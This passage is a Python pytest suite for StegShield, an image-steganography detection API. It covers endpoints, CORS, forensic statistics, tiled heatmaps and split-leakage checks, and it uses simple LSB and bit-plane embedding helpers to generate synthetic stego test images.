"""End-to-end verification suite for StegShield (16 pytest checks).

Covers data split group integrity, FastAPI inference/dashboard/scan-store
endpoints, CORS policy, demo gallery coverage and diversity, KV & classical
forensics statistics, LSB/SSB-4/S-UNIWARD payload extraction (API + CLI),
tiled scanning localization, risk-score band alignment, Low-risk command
suppression, and tiled-ensemble evaluation metrics.
"""

from __future__ import annotations

import base64
import csv
import importlib
import inspect
import io
import json
import math
import os
import re
import subprocess
import sys
from pathlib import Path
from typing import Any, Callable, Iterable, Optional

import numpy as np
import pytest
from fastapi.testclient import TestClient
from PIL import Image

REPO_ROOT = Path(__file__).resolve().parents[1]
PNG_SIGNATURE = b"\x89PNG\r\n\x1a\n"

ALLOWED_ORIGINS = [
    "chrome-extension://abcdefghijklmnop",
    "http://localhost:3000",
    "http://127.0.0.1:8000",
]

REQUIRED_METRIC_SECTIONS = ("gap_benchmark", "texture_auc", "csm_qf")
REQUIRED_METRIC_COLUMN = "tiled_ensemble_weighted_auc"


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------


@pytest.fixture(scope="module")
def client() -> Iterable[TestClient]:
    """Yield a FastAPI TestClient with lifespan startup/shutdown executed."""
    if str(REPO_ROOT) not in sys.path:
        sys.path.insert(0, str(REPO_ROOT))
    from api.main import app

    with TestClient(app) as test_client:
        yield test_client


# ---------------------------------------------------------------------------
# Synthetic image & steganography helpers
# ---------------------------------------------------------------------------


def _make_clean_rgb_image(width: int, height: int) -> np.ndarray:
    """Create a smooth deterministic RGB uint8 image with low KV residual."""
    y = np.linspace(0.0, 2.0 * np.pi, height, dtype=np.float64)[:, None]
    x = np.linspace(0.0, 2.0 * np.pi, width, dtype=np.float64)[None, :]

    r = 128.0 + 48.0 * np.sin(0.5 * x) * np.cos(0.5 * y)
    g = 128.0 + 44.0 * np.cos(0.4 * x + 0.3 * y)
    b = 128.0 + 42.0 * np.sin(0.3 * x - 0.5 * y)

    rgb = np.stack([r, g, b], axis=-1)
    return np.clip(np.rint(rgb), 32, 224).astype(np.uint8)


def _encode_png_bytes(arr: np.ndarray) -> bytes:
    """Encode an RGB/grayscale uint8 numpy array to lossless PNG bytes."""
    mode = "RGB" if arr.ndim == 3 else "L"
    img = Image.fromarray(np.asarray(arr, dtype=np.uint8), mode=mode)
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def _bytes_to_bits_msb(payload: bytes) -> np.ndarray:
    """Convert raw bytes into an MSB-first array of 0/1 bits."""
    return np.unpackbits(np.frombuffer(payload, dtype=np.uint8), bitorder="big")


def _embed_lsb(
    arr: np.ndarray,
    payload: bytes,
    channel: Optional[int] = None,
) -> np.ndarray:
    """Embed payload bits into bitplane 0 (LSB) of an RGB uint8 image."""
    out = arr.copy()
    bits = _bytes_to_bits_msb(payload)
    if channel is None:
        flat = out.reshape(-1)
        assert bits.size <= flat.size, "Payload exceeds image LSB capacity"
        flat[: bits.size] = (flat[: bits.size] & 0xFE) | bits
    else:
        flat = out[:, :, channel].reshape(-1)
        assert bits.size <= flat.size, "Payload exceeds channel LSB capacity"
        flat[: bits.size] = (flat[: bits.size] & 0xFE) | bits
        out[:, :, channel] = flat.reshape(out.shape[:2])
    return out


def _ssb4_adjust_pixel(value: int, target_bit: int) -> int:
    """Set bit 3 (4th bit, mask 0x08) with minimum pixel distortion (<= +/-4)."""
    if ((value >> 3) & 1) == target_bit:
        return value
    for delta in range(1, 9):
        up = value + delta
        if up <= 255 and ((up >> 3) & 1) == target_bit:
            return up
        down = value - delta
        if down >= 0 and ((down >> 3) & 1) == target_bit:
            return down
    return value ^ 0x08


def _embed_ssb4(
    arr: np.ndarray,
    payload: bytes,
    channel: Optional[int] = None,
) -> np.ndarray:
    """Embed payload bits into bitplane 3 (SSB-4, 4th bit) via Rodrigues rule."""
    out = arr.copy()
    bits = _bytes_to_bits_msb(payload)
    if channel is None:
        flat = out.reshape(-1)
        assert bits.size <= flat.size, "Payload exceeds image SSB-4 capacity"
        for idx, bit in enumerate(bits):
            flat[idx] = _ssb4_adjust_pixel(int(flat[idx]), int(bit))
    else:
        flat = out[:, :, channel].reshape(-1)
        assert bits.size <= flat.size, "Payload exceeds channel SSB-4 capacity"
        for idx, bit in enumerate(bits):
            flat[idx] = _ssb4_adjust_pixel(int(flat[idx]), int(bit))
        out[:, :, channel] = flat.reshape(out.shape[:2])
    return out


def _perturb_bottom_right_quadrant(arr: np.ndarray) -> np.ndarray:
    """Apply spatial stego perturbation exclusively to [256:512, 256:512]."""
    assert arr.shape[:2] == (512, 512), f"Expected 512x512 image, got {arr.shape}"
    out = arr.copy()
    rng = np.random.default_rng(2026)

    patch = out[256:512, 256:512].copy()
    # Apply high-payload LSB + bit-1 replacement + SSB-4 bit-3 flips in [256:512, 256:512]
    lsb_noise = rng.integers(0, 4, size=patch.shape, dtype=np.uint8)
    patch = (patch & 0xFC) | lsb_noise
    ssb4_bits = rng.integers(0, 2, size=patch.shape, dtype=np.uint8)
    mismatch = ((patch >> 3) & 1) != ssb4_bits
    patch_int = patch.astype(np.int16)
    # Shift mismatched pixels by +/-4 into the adjacent bit-3 parity block
    rem = patch_int & 0x07
    step = np.where(rem >= 4, 8 - rem, -(rem + 1))
    adjusted = np.clip(patch_int + np.where(mismatch, step, 0), 0, 255).astype(np.uint8)
    out[256:512, 256:512] = adjusted

    assert np.array_equal(out[:256, :256], arr[:256, :256])
    assert not np.array_equal(out[256:512, 256:512], arr[256:512, 256:512])
    return out


# ---------------------------------------------------------------------------
# Split-manifest & dataset discovery helpers
# ---------------------------------------------------------------------------


def _read_tabular_file(path: Path) -> list[dict[str, Any]]:
    """Read rows from a CSV, JSON, or JSONL split file."""
    suffix = path.suffix.lower()
    if suffix == ".csv":
        with path.open("r", encoding="utf-8", newline="") as fh:
            return [dict(row) for row in csv.DictReader(fh)]
    if suffix == ".jsonl":
        rows: list[dict[str, Any]] = []
        with path.open("r", encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if line:
                    rows.append(json.loads(line))
        return rows
    if suffix == ".json":
        with path.open("r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            return [dict(item) for item in data]
        if isinstance(data, dict):
            for key in ("rows", "records", "items", "samples"):
                if isinstance(data.get(key), list):
                    return [dict(item) for item in data[key]]
    return []


def _normalize_split_name(raw: str) -> Optional[str]:
    val = str(raw).strip().lower()
    if val in {"train", "training"}:
        return "train"
    if val in {"val", "valid", "validation", "dev"}:
        return "val"
    if val in {"test", "testing", "eval"}:
        return "test"
    return None


def _candidate_split_dirs() -> list[Path]:
    dirs = [
        REPO_ROOT / "data" / "splits",
        REPO_ROOT / "artifacts" / "splits",
        REPO_ROOT / "splits",
        REPO_ROOT / "data",
        REPO_ROOT / "artifacts",
        REPO_ROOT,
    ]
    data_dir = os.environ.get("STEGSHIELD_DATA_DIR")
    if data_dir:
        base = Path(data_dir)
        dirs.extend([base / "splits", base])
    seen: set[Path] = set()
    ordered: list[Path] = []
    for d in dirs:
        resolved = d.resolve()
        if resolved not in seen and resolved.is_dir():
            seen.add(resolved)
            ordered.append(resolved)
    return ordered


def _load_split_records() -> dict[str, list[dict[str, Any]]]:
    """Locate and load train/val/test split records generated by prepare_splits.py."""
    for directory in _candidate_split_dirs():
        # Pattern A: separate train/val/test files
        for ext in (".csv", ".jsonl", ".json"):
            train_f = directory / f"train{ext}"
            val_f = directory / f"val{ext}"
            if not val_f.is_file():
                val_f = directory / f"validation{ext}"
            test_f = directory / f"test{ext}"
            if train_f.is_file() and val_f.is_file() and test_f.is_file():
                return {
                    "train": _read_tabular_file(train_f),
                    "val": _read_tabular_file(val_f),
                    "test": _read_tabular_file(test_f),
                }

        # Pattern B: single combined manifest with a `split` column
        for stem in ("splits", "dataset_splits", "manifest", "all_splits"):
            for ext in (".csv", ".jsonl", ".json"):
                combined = directory / f"{stem}{ext}"
                if not combined.is_file():
                    continue
                if ext == ".json":
                    with combined.open("r", encoding="utf-8") as fh:
                        raw = json.load(fh)
                    if isinstance(raw, dict) and {"train", "test"} <= set(raw.keys()):
                        val_key = "val" if "val" in raw else "validation"
                        if val_key in raw and isinstance(raw["train"], list):
                            return {
                                "train": raw["train"],
                                "val": raw[val_key],
                                "test": raw["test"],
                            }
                rows = _read_tabular_file(combined)
                if rows and any(k in rows[0] for k in ("split", "partition", "subset")):
                    split_col = next(
                        k for k in ("split", "partition", "subset") if k in rows[0]
                    )
                    grouped: dict[str, list[dict[str, Any]]] = {
                        "train": [],
                        "val": [],
                        "test": [],
                    }
                    for row in rows:
                        norm = _normalize_split_name(row.get(split_col, ""))
                        if norm is not None:
                            grouped[norm].append(row)
                    if all(grouped.values()):
                        return grouped

    return {}


def _extract_group_key(row: dict[str, Any]) -> str:
    """Extract the canonical group identifier used to prevent split leakage."""
    for key in (
        "group_id",
        "group",
        "cover_id",
        "source_id",
        "base_id",
        "pair_id",
        "origin_id",
        "image_group",
        "stem",
    ):
        val = row.get(key)
        if val is not None and str(val).strip() != "":
            return str(val).strip()

    dataset = str(
        row.get("dataset")
        or row.get("source")
        or row.get("source_dataset")
        or ""
    ).strip()
    path_val = str(
        row.get("path")
        or row.get("filepath")
        or row.get("image_path")
        or row.get("filename")
        or ""
    ).strip()
    assert path_val, f"Split row lacks both group_id and path columns: {row}"
    stem = Path(path_val).stem
    stem = re.sub(
        r"(_(lsb|ssb4|ssb_4|suniward|s_uniward|stego|cover|clean))+$",
        "",
        stem,
        flags=re.IGNORECASE,
    )
    return f"{dataset}::{stem}" if dataset else stem


def _extract_row_path(row: dict[str, Any]) -> Optional[str]:
    for key in ("path", "filepath", "image_path", "file_path", "rel_path"):
        val = row.get(key)
        if val is not None and str(val).strip():
            return str(val).strip()
    return None


def _is_class_zero(record: dict[str, Any]) -> bool:
    """Return True if a gallery item or split record belongs to Class 0 (Clean)."""
    for key in ("class_id", "label", "true_label", "ground_truth", "target", "y"):
        if key in record and record[key] is not None:
            val = record[key]
            if isinstance(val, (int, float)) and int(val) == 0:
                return True
            sval = str(val).strip().lower()
            if sval in {"0", "clean", "cover", "benign", "class_0", "class 0"}:
                return True
            if sval.isdigit() and int(sval) != 0:
                return False
    for key in ("class_name", "category", "type", "ground_truth_label", "expected"):
        val = record.get(key)
        if val is not None and str(val).strip().lower() in {"clean", "cover", "benign"}:
            return True
    return False


def _resolve_existing_image(raw_path: str) -> Optional[Path]:
    """Resolve a split image path against repo root and STEGSHIELD_DATA_DIR."""
    p = Path(raw_path)
    if p.is_file():
        return p
    candidate = REPO_ROOT / p
    if candidate.is_file():
        return candidate
    data_dir = os.environ.get("STEGSHIELD_DATA_DIR")
    if data_dir:
        candidate = Path(data_dir) / p
        if candidate.is_file():
            return candidate
    return None


def _load_clean_512_test_image(client: TestClient) -> np.ndarray:
    """Load a clean 512x512 RGB test image if available, else synthesize one."""
    splits = _load_split_records()
    for row in splits.get("test", []):
        if not _is_class_zero(row):
            continue
        raw_path = _extract_row_path(row)
        if not raw_path:
            continue
        img_path = _resolve_existing_image(raw_path)
        if img_path is None:
            continue
        try:
            with Image.open(img_path) as img:
                if img.size == (512, 512):
                    return np.asarray(img.convert("RGB"), dtype=np.uint8)
        except Exception:
            continue

    # Fallback 1: check demo gallery Class 0 entries for a 512x512 clean image
    resp = client.get("/demo/gallery")
    if resp.status_code == 200:
        for idx, item in enumerate(_extract_gallery_items(resp.json())):
            if not _is_class_zero(item):
                continue
            item_idx = item.get("index", item.get("id", idx))
            img_resp = client.get(f"/demo/image/{item_idx}")
            if img_resp.status_code != 200:
                continue
            try:
                with Image.open(io.BytesIO(img_resp.content)) as img:
                    if img.size == (512, 512):
                        return np.asarray(img.convert("RGB"), dtype=np.uint8)
            except Exception:
                continue

    # Fallback 2: clean deterministic synthetic 512x512 cover
    return _make_clean_rgb_image(512, 512)


# ---------------------------------------------------------------------------
# Response-parsing helpers
# ---------------------------------------------------------------------------


def _extract_gallery_items(payload: Any) -> list[dict[str, Any]]:
    if isinstance(payload, list):
        return [x for x in payload if isinstance(x, dict)]
    if isinstance(payload, dict):
        for key in ("items", "images", "gallery", "samples", "entries", "demo_images"):
            val = payload.get(key)
            if isinstance(val, list):
                return [x for x in val if isinstance(x, dict)]
    return []


def _extract_scans_list(payload: Any) -> list[dict[str, Any]]:
    if isinstance(payload, list):
        return [x for x in payload if isinstance(x, dict)]
    if isinstance(payload, dict):
        for key in ("scans", "items", "records", "history", "data"):
            val = payload.get(key)
            if isinstance(val, list):
                return [x for x in val if isinstance(x, dict)]
    return []


def _decode_heatmap_png(data: dict[str, Any]) -> tuple[bytes, Image.Image]:
    """Locate, decode, and validate the stitched PNG heatmap from /analyze."""
    heatmap_keys = (
        "heatmap_base64",
        "heatmap_png",
        "heatmap",
        "heatmap_b64",
        "stitched_heatmap",
        "stitched_heatmap_base64",
        "gradcam_heatmap",
        "heatmap_data_uri",
    )

    candidate: Any = None
    containers = [data]
    for subkey in ("tile_analysis", "visualizations", "artifacts", "explainability"):
        if isinstance(data.get(subkey), dict):
            containers.append(data[subkey])

    for container in containers:
        for key in heatmap_keys:
            val = container.get(key)
            if val:
                candidate = val
                break
        if candidate is not None:
            break

    if isinstance(candidate, dict):
        for key in ("base64", "png_base64", "data", "data_uri", "image"):
            if candidate.get(key):
                candidate = candidate[key]
                break

    assert isinstance(candidate, str) and candidate.strip(), (
        f"Expected base64-encoded PNG heatmap in /analyze response keys: "
        f"{list(data.keys())}"
    )

    b64_str = candidate.strip()
    if "," in b64_str and b64_str.lower().startswith("data:image/"):
        b64_str = b64_str.split(",", 1)[1]

    raw = base64.b64decode(b64_str, validate=True)
    assert raw.startswith(PNG_SIGNATURE), "Decoded heatmap is not a valid PNG file"
    img = Image.open(io.BytesIO(raw))
    img.load()
    assert img.format == "PNG", f"Expected PNG format, got {img.format}"
    return raw, img


def _extract_tiles(tile_analysis: dict[str, Any]) -> tuple[int, list[dict[str, Any]]]:
    """Extract tile count and per-tile records from tile_analysis."""
    tiles: list[dict[str, Any]] = []
    for key in ("tiles", "tile_scores", "tile_results", "grid", "patches"):
        val = tile_analysis.get(key)
        if isinstance(val, list):
            tiles = [t for t in val if isinstance(t, dict)]
            break

    count: Optional[int] = None
    for key in ("num_tiles", "tile_count", "total_tiles", "count"):
        if isinstance(tile_analysis.get(key), int):
            count = int(tile_analysis[key])
            break
    if count is None:
        count = len(tiles)
    return count, tiles


def _extract_tile_score(tile: dict[str, Any]) -> float:
    for key in (
        "score",
        "stego_probability",
        "probability",
        "ensemble_score",
        "ensemble_probability",
        "fused_risk_score",
        "fused_stego_prob",
        "risk_score",
        "p_stego",
        "prob",
        "confidence",
        "malicious_prob",
    ):
        val = tile.get(key)
        if isinstance(val, (int, float)) and not isinstance(val, bool):
            return float(val)
    raise AssertionError(f"Unable to locate numeric tile score in tile dict: {tile}")


def _extract_tile_xy(tile: dict[str, Any]) -> Optional[tuple[int, int]]:
    """Extract (x, y) top-left pixel coordinates of a tile if present."""
    if "x" in tile and "y" in tile:
        return int(tile["x"]), int(tile["y"])
    if "x0" in tile and "y0" in tile:
        return int(tile["x0"]), int(tile["y0"])
    if "left" in tile and "top" in tile:
        return int(tile["left"]), int(tile["top"])
    for box_key in ("bbox", "box", "coords", "rect", "region"):
        box = tile.get(box_key)
        if isinstance(box, (list, tuple)) and len(box) >= 2:
            return int(box[0]), int(box[1])
        if isinstance(box, dict) and "x" in box and "y" in box:
            return int(box["x"]), int(box["y"])
    return None


def _expected_risk_band(score: float) -> str:
    """Canonical StegShield risk bands: 0-40 Low, 40-75 Medium, 75-100 High."""
    if score < 40.0:
        return "low"
    if score < 75.0:
        return "medium"
    return "high"


def _normalize_risk_band(raw: Any) -> str:
    text = str(raw).strip().lower()
    if any(tok in text for tok in ("low", "clean", "safe", "benign")):
        return "low"
    if any(tok in text for tok in ("med", "mod", "suspicious", "warn")):
        return "medium"
    if any(tok in text for tok in ("high", "crit", "malicious", "danger", "stego")):
        return "high"
    raise AssertionError(f"Unrecognized risk band/level value: {raw!r}")


def _extract_risk_score_and_band(data: dict[str, Any]) -> tuple[float, str]:
    score: Optional[float] = None
    for key in ("risk_score", "score"):
        val = data.get(key)
        if isinstance(val, (int, float)) and not isinstance(val, bool):
            score = float(val)
            break
    assert score is not None, f"Missing numeric risk_score in response: {list(data.keys())}"

    band_raw: Any = None
    for key in ("risk_level", "risk_band", "risk_category", "severity", "verdict"):
        if data.get(key) is not None:
            band_raw = data[key]
            break
    assert band_raw is not None, f"Missing risk_level/risk_band in response: {list(data.keys())}"
    return score, _normalize_risk_band(band_raw)


def _extract_detected_commands(data: dict[str, Any]) -> list[Any]:
    """Collect any reported suspicious/executable command hits from /analyze."""
    cmd_keys = (
        "detected_commands",
        "suspicious_commands",
        "commands",
        "command_indicators",
        "shell_commands",
        "malicious_commands",
        "extracted_commands",
        "ioc_commands",
    )
    containers = [data]
    for subkey in ("payload", "payload_preview",
        "payload_extraction", "extracted_payload", "payload_analysis", "forensics"):
        sub = data.get(subkey)
        if isinstance(sub, dict):
            containers.append(sub)

    found: list[Any] = []
    for container in containers:
        for key in cmd_keys:
            val = container.get(key)
            if isinstance(val, list):
                found.extend(val)
            elif isinstance(val, str) and val.strip():
                found.append(val.strip())
    return found


def _call_with_image_input(
    fn: Callable[..., Any],
    img_arr: np.ndarray,
    img_pil: Image.Image,
    img_path: Path,
    extra_kwargs: Optional[dict[str, Any]] = None,
) -> Any:
    """Invoke a forensics function regardless of whether it takes ndarray/PIL/Path."""
    kwargs = extra_kwargs or {}
    last_err: Optional[Exception] = None
    for candidate in (img_arr, img_pil, str(img_path), img_path):
        try:
            return fn(candidate, **kwargs)
        except (TypeError, AttributeError, ValueError) as exc:
            last_err = exc
    raise AssertionError(
        f"Failed invoking {fn.__module__}.{fn.__name__} with ndarray, PIL.Image, or path: {last_err}"
    )


def _collect_finite_numbers(obj: Any) -> list[float]:
    """Recursively collect all numeric scalars from a nested dict/list/ndarray."""
    nums: list[float] = []
    if isinstance(obj, bool) or obj is None:
        return nums
    if isinstance(obj, (int, float, np.integer, np.floating)):
        nums.append(float(obj))
    elif isinstance(obj, np.ndarray):
        if np.issubdtype(obj.dtype, np.number):
            nums.extend(float(v) for v in obj.ravel())
    elif isinstance(obj, dict):
        for v in obj.values():
            nums.extend(_collect_finite_numbers(v))
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            nums.extend(_collect_finite_numbers(v))
    return nums


# ---------------------------------------------------------------------------
# 1. Data splits: zero group leakage
# ---------------------------------------------------------------------------


def test_splits_zero_group_leakage() -> None:
    """Verify train/val/test splits exist and share zero cover/stego groups."""
    splits = _load_split_records()
    assert splits, (
        "Could not locate train/val/test split manifests. "
        "Run `python prepare_splits.py` before running pytest."
    )

    for split_name in ("train", "val", "test"):
        assert splits.get(split_name), f"Split '{split_name}' is empty or missing"

    groups = {
        split_name: {_extract_group_key(row) for row in rows}
        for split_name, rows in splits.items()
    }

    assert groups["train"].isdisjoint(groups["val"]), (
        f"Group leakage between train and val: "
        f"{len(groups['train'] & groups['val'])} overlapping groups"
    )
    assert groups["train"].isdisjoint(groups["test"]), (
        f"Group leakage between train and test: "
        f"{len(groups['train'] & groups['test'])} overlapping groups"
    )
    assert groups["val"].isdisjoint(groups["test"]), (
        f"Group leakage between val and test: "
        f"{len(groups['val'] & groups['test'])} overlapping groups"
    )

    # Also enforce zero file-path overlap when paths are present
    paths = {
        split_name: {
            p for row in rows if (p := _extract_row_path(row)) is not None
        }
        for split_name, rows in splits.items()
    }
    if all(paths.values()):
        assert paths["train"].isdisjoint(paths["val"]), "Filepath overlap: train vs val"
        assert paths["train"].isdisjoint(paths["test"]), "Filepath overlap: train vs test"
        assert paths["val"].isdisjoint(paths["test"]), "Filepath overlap: val vs test"


# ---------------------------------------------------------------------------
# 2. Health endpoint
# ---------------------------------------------------------------------------


def test_health_endpoint(client: TestClient) -> None:
    """GET /health must report model_loaded, residual_ml_loaded, tiling_enabled."""
    resp = client.get("/health")
    assert resp.status_code == 200
    body = resp.json()

    assert body.get("model_loaded") is True, f"model_loaded not True: {body}"
    assert body.get("residual_ml_loaded") is True, f"residual_ml_loaded not True: {body}"
    assert body.get("tiling_enabled") is True, f"tiling_enabled not True: {body}"


# ---------------------------------------------------------------------------
# 3. Analyze endpoint schema & stitched heatmap dimensions
# ---------------------------------------------------------------------------


def test_analyze_endpoint_schema(client: TestClient) -> None:
    """POST /analyze returns full schema, tile_analysis, and <=1024px matched PNG heatmap."""
    width, height = 512, 384
    assert max(width, height) <= 1024
    img_arr = _make_clean_rgb_image(width, height)
    png_bytes = _encode_png_bytes(img_arr)

    resp = client.post(
        "/analyze",
        files={"file": ("schema_probe.png", png_bytes, "image/png")},
    )
    assert resp.status_code == 200, f"/analyze failed: {resp.status_code} {resp.text}"
    data = resp.json()
    assert isinstance(data, dict)

    # Risk score & risk level/band
    risk_score, risk_band = _extract_risk_score_and_band(data)
    assert 0.0 <= risk_score <= 100.0
    assert risk_band in {"low", "medium", "high"}

    # Classification / probability fields
    prob_keys = (
        "stego_probability",
        "probability",
        "probabilities",
        "class_probabilities",
        "predicted_class",
        "prediction",
        "confidence",
    )
    assert any(k in data and data[k] is not None for k in prob_keys), (
        f"Missing prediction/probability fields in /analyze response: {list(data.keys())}"
    )

    # tile_analysis schema
    assert "tile_analysis" in data and isinstance(data["tile_analysis"], dict), (
        f"Missing tile_analysis dict in /analyze response: {list(data.keys())}"
    )
    tile_analysis = data["tile_analysis"]
    assert isinstance(tile_analysis.get("full_coverage"), bool), (
        f"tile_analysis missing boolean full_coverage: {tile_analysis}"
    )
    tile_count, tiles = _extract_tiles(tile_analysis)
    assert tile_count >= 1, f"Expected >= 1 tile in tile_analysis: {tile_analysis}"
    if tiles:
        for tile in tiles:
            score = _extract_tile_score(tile)
            assert math.isfinite(score)

    # Forensics and payload extraction sections
    forensics_keys = (
        "forensics",
        "forensic_metrics",
        "forensic_stats",
        "stats",
        "statistical_forensics",
        "classical_stats",
    )
    assert any(isinstance(data.get(k), dict) and data[k] for k in forensics_keys), (
        f"Missing forensics statistics section in /analyze response: {list(data.keys())}"
    )

    payload_keys = (
        "payload_preview",
        "payload",
        "payload_extraction",
        "extracted_payload",
        "payload_analysis",
    )
    assert any(isinstance(data.get(k), dict) for k in payload_keys), (
        f"Missing payload extraction section in /analyze response: {list(data.keys())}"
    )

    # Stitched PNG heatmap must match exact input image dimensions when <= 1024px
    _, heatmap_img = _decode_heatmap_png(data)
    assert heatmap_img.size == (width, height), (
        f"Stitched heatmap size {heatmap_img.size} != input dimensions {(width, height)}"
    )


# ---------------------------------------------------------------------------
# 4, 5, 6. CORS headers for allowed origins (3 parametrized checks)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("origin", ALLOWED_ORIGINS)
def test_cors_headers_allowed_origins(client: TestClient, origin: str) -> None:
    """Verify CORS allows extension and local origins on both GET and preflight OPTIONS."""
    get_resp = client.get("/health", headers={"Origin": origin})
    assert get_resp.status_code == 200
    allow_origin_get = get_resp.headers.get("access-control-allow-origin")
    assert allow_origin_get in (origin, "*"), (
        f"Origin {origin!r} not allowed on GET /health; got {allow_origin_get!r}"
    )

    opt_resp = client.options(
        "/analyze",
        headers={
            "Origin": origin,
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "content-type",
        },
    )
    assert opt_resp.status_code in (200, 204), (
        f"CORS preflight failed for {origin!r}: {opt_resp.status_code} {opt_resp.text}"
    )
    allow_origin_opt = opt_resp.headers.get("access-control-allow-origin")
    assert allow_origin_opt in (origin, "*"), (
        f"Origin {origin!r} not allowed on OPTIONS /analyze; got {allow_origin_opt!r}"
    )


# ---------------------------------------------------------------------------
# 7 & 8. Demo gallery & demo image indexing
# ---------------------------------------------------------------------------


def test_demo_gallery_endpoint(client: TestClient) -> None:
    """GET /demo/gallery returns a non-empty list of demo image descriptors."""
    resp = client.get("/demo/gallery")
    assert resp.status_code == 200, f"/demo/gallery failed: {resp.status_code} {resp.text}"
    items = _extract_gallery_items(resp.json())
    assert len(items) > 0, f"Expected non-empty demo gallery, got: {resp.json()}"
    for item in items:
        assert isinstance(item, dict) and len(item) > 0


def test_demo_image_valid_and_out_of_range(client: TestClient) -> None:
    """GET /demo/image/0 returns a valid image (200) and /demo/image/999 returns 404."""
    valid_resp = client.get("/demo/image/0")
    assert valid_resp.status_code == 200, (
        f"Expected 200 for /demo/image/0, got {valid_resp.status_code}"
    )
    assert valid_resp.headers.get("content-type", "").lower().startswith("image/"), (
        f"Unexpected content-type for /demo/image/0: {valid_resp.headers.get('content-type')}"
    )
    with Image.open(io.BytesIO(valid_resp.content)) as img:
        img.load()
        assert img.width > 0 and img.height > 0

    oob_resp = client.get("/demo/image/999")
    assert oob_resp.status_code == 404, (
        f"Expected 404 for /demo/image/999, got {oob_resp.status_code}"
    )


# ---------------------------------------------------------------------------
# 9. Forensics statistics: KV residual & classical features
# ---------------------------------------------------------------------------


def test_forensics_stats_kv_and_classical(tmp_path: Path) -> None:
    """Verify forensics.stats computes finite KV residual and classical features."""
    if str(REPO_ROOT) not in sys.path:
        sys.path.insert(0, str(REPO_ROOT))
    stats_mod = importlib.import_module("forensics.stats")

    clean_arr = _make_clean_rgb_image(256, 256)
    rng = np.random.default_rng(7)
    stego_arr = clean_arr.copy()
    stego_arr = (stego_arr & 0xFE) | rng.integers(0, 2, size=stego_arr.shape, dtype=np.uint8)
    # Add subtle +/-2 residual noise to guarantee strong KV high-pass response
    noise = rng.integers(-2, 3, size=stego_arr.shape, dtype=np.int16)
    stego_arr = np.clip(stego_arr.astype(np.int16) + noise, 0, 255).astype(np.uint8)

    clean_pil = Image.fromarray(clean_arr, mode="RGB")
    stego_pil = Image.fromarray(stego_arr, mode="RGB")
    clean_path = tmp_path / "clean_stats.png"
    stego_path = tmp_path / "stego_stats.png"
    clean_pil.save(clean_path, format="PNG")
    stego_pil.save(stego_path, format="PNG")

    combined_fn = next(
        (
            getattr(stats_mod, name)
            for name in (
                "compute_forensic_stats",
                "extract_forensic_stats",
                "analyze_forensics",
                "compute_all_stats",
                "extract_all_features",
                "compute_stats",
                "extract_stats",
                "analyze_image",
            )
            if callable(getattr(stats_mod, name, None))
        ),
        None,
    )
    kv_fn = next(
        (
            getattr(stats_mod, name)
            for name in (
                "extract_kv_features",
                "compute_kv_features",
                "kv_residual_features",
                "compute_kv_stats",
                "extract_residual_features",
                "compute_kv_residual",
                "kv_residual",
                "apply_kv_filter",
            )
            if callable(getattr(stats_mod, name, None))
        ),
        None,
    )
    classical_fn = next(
        (
            getattr(stats_mod, name)
            for name in (
                "extract_classical_features",
                "compute_classical_stats",
                "classical_forensics",
                "classical_stats",
                "extract_classical_stats",
            )
            if callable(getattr(stats_mod, name, None))
        ),
        None,
    )

    assert combined_fn or (kv_fn and classical_fn), (
        f"Could not find KV/classical forensics callables in forensics.stats; "
        f"exports={sorted(n for n in dir(stats_mod) if not n.startswith('_'))}"
    )

    if combined_fn is not None:
        clean_res = _call_with_image_input(combined_fn, clean_arr, clean_pil, clean_path)
        stego_res = _call_with_image_input(combined_fn, stego_arr, stego_pil, stego_path)
        clean_nums = _collect_finite_numbers(clean_res)
        stego_nums = _collect_finite_numbers(stego_res)
        assert clean_nums and stego_nums
        assert all(math.isfinite(v) for v in clean_nums)
        assert all(math.isfinite(v) for v in stego_nums)
        assert clean_res != stego_res, "Forensic stats did not respond to stego perturbation"

        if isinstance(clean_res, dict):
            flat_keys = " ".join(str(k).lower() for k in _flatten_keys(clean_res))
            assert any(tok in flat_keys for tok in ("kv", "residual", "highpass")), (
                f"Combined forensic stats missing KV residual entries: {list(clean_res.keys())}"
            )
            assert any(
                tok in flat_keys
                for tok in ("chi", "entropy", "rs", "spa", "lsb", "pov", "hist", "classical")
            ), f"Combined forensic stats missing classical entries: {list(clean_res.keys())}"

    if kv_fn is not None:
        kv_clean = _call_with_image_input(kv_fn, clean_arr, clean_pil, clean_path)
        kv_stego = _call_with_image_input(kv_fn, stego_arr, stego_pil, stego_path)
        kv_clean_nums = _collect_finite_numbers(kv_clean)
        kv_stego_nums = _collect_finite_numbers(kv_stego)
        assert kv_clean_nums and kv_stego_nums
        assert all(math.isfinite(v) for v in kv_clean_nums)
        assert all(math.isfinite(v) for v in kv_stego_nums)
        assert not np.allclose(kv_clean_nums, kv_stego_nums), (
            "KV residual output identical for clean and perturbed images"
        )

    if classical_fn is not None:
        cl_clean = _call_with_image_input(classical_fn, clean_arr, clean_pil, clean_path)
        cl_stego = _call_with_image_input(classical_fn, stego_arr, stego_pil, stego_path)
        cl_clean_nums = _collect_finite_numbers(cl_clean)
        cl_stego_nums = _collect_finite_numbers(cl_stego)
        assert cl_clean_nums and cl_stego_nums
        assert all(math.isfinite(v) for v in cl_clean_nums)
        assert all(math.isfinite(v) for v in cl_stego_nums)
        assert not np.allclose(cl_clean_nums, cl_stego_nums), (
            "Classical forensic features identical for clean and LSB-perturbed images"
        )


def _flatten_keys(obj: Any) -> list[str]:
    keys: list[str] = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            keys.append(str(k))
            keys.extend(_flatten_keys(v))
    elif isinstance(obj, (list, tuple)):
        for item in obj:
            keys.extend(_flatten_keys(item))
    return keys


# ---------------------------------------------------------------------------
# 10. Payload extractor: real LSB, real SSB-4, and S-UNIWARD unextractable_adaptive
# ---------------------------------------------------------------------------


def _find_payload_extractor_fn(mod: Any) -> Callable[..., Any]:
    for name in (
        "extract_payload",
        "extract_hidden_payload",
        "analyze_payload",
        "extract_from_image",
        "run_extraction",
        "extract",
    ):
        fn = getattr(mod, name, None)
        if callable(fn):
            return fn
    raise AssertionError(
        f"Could not find payload extraction entry point in forensics.payload_extractor; "
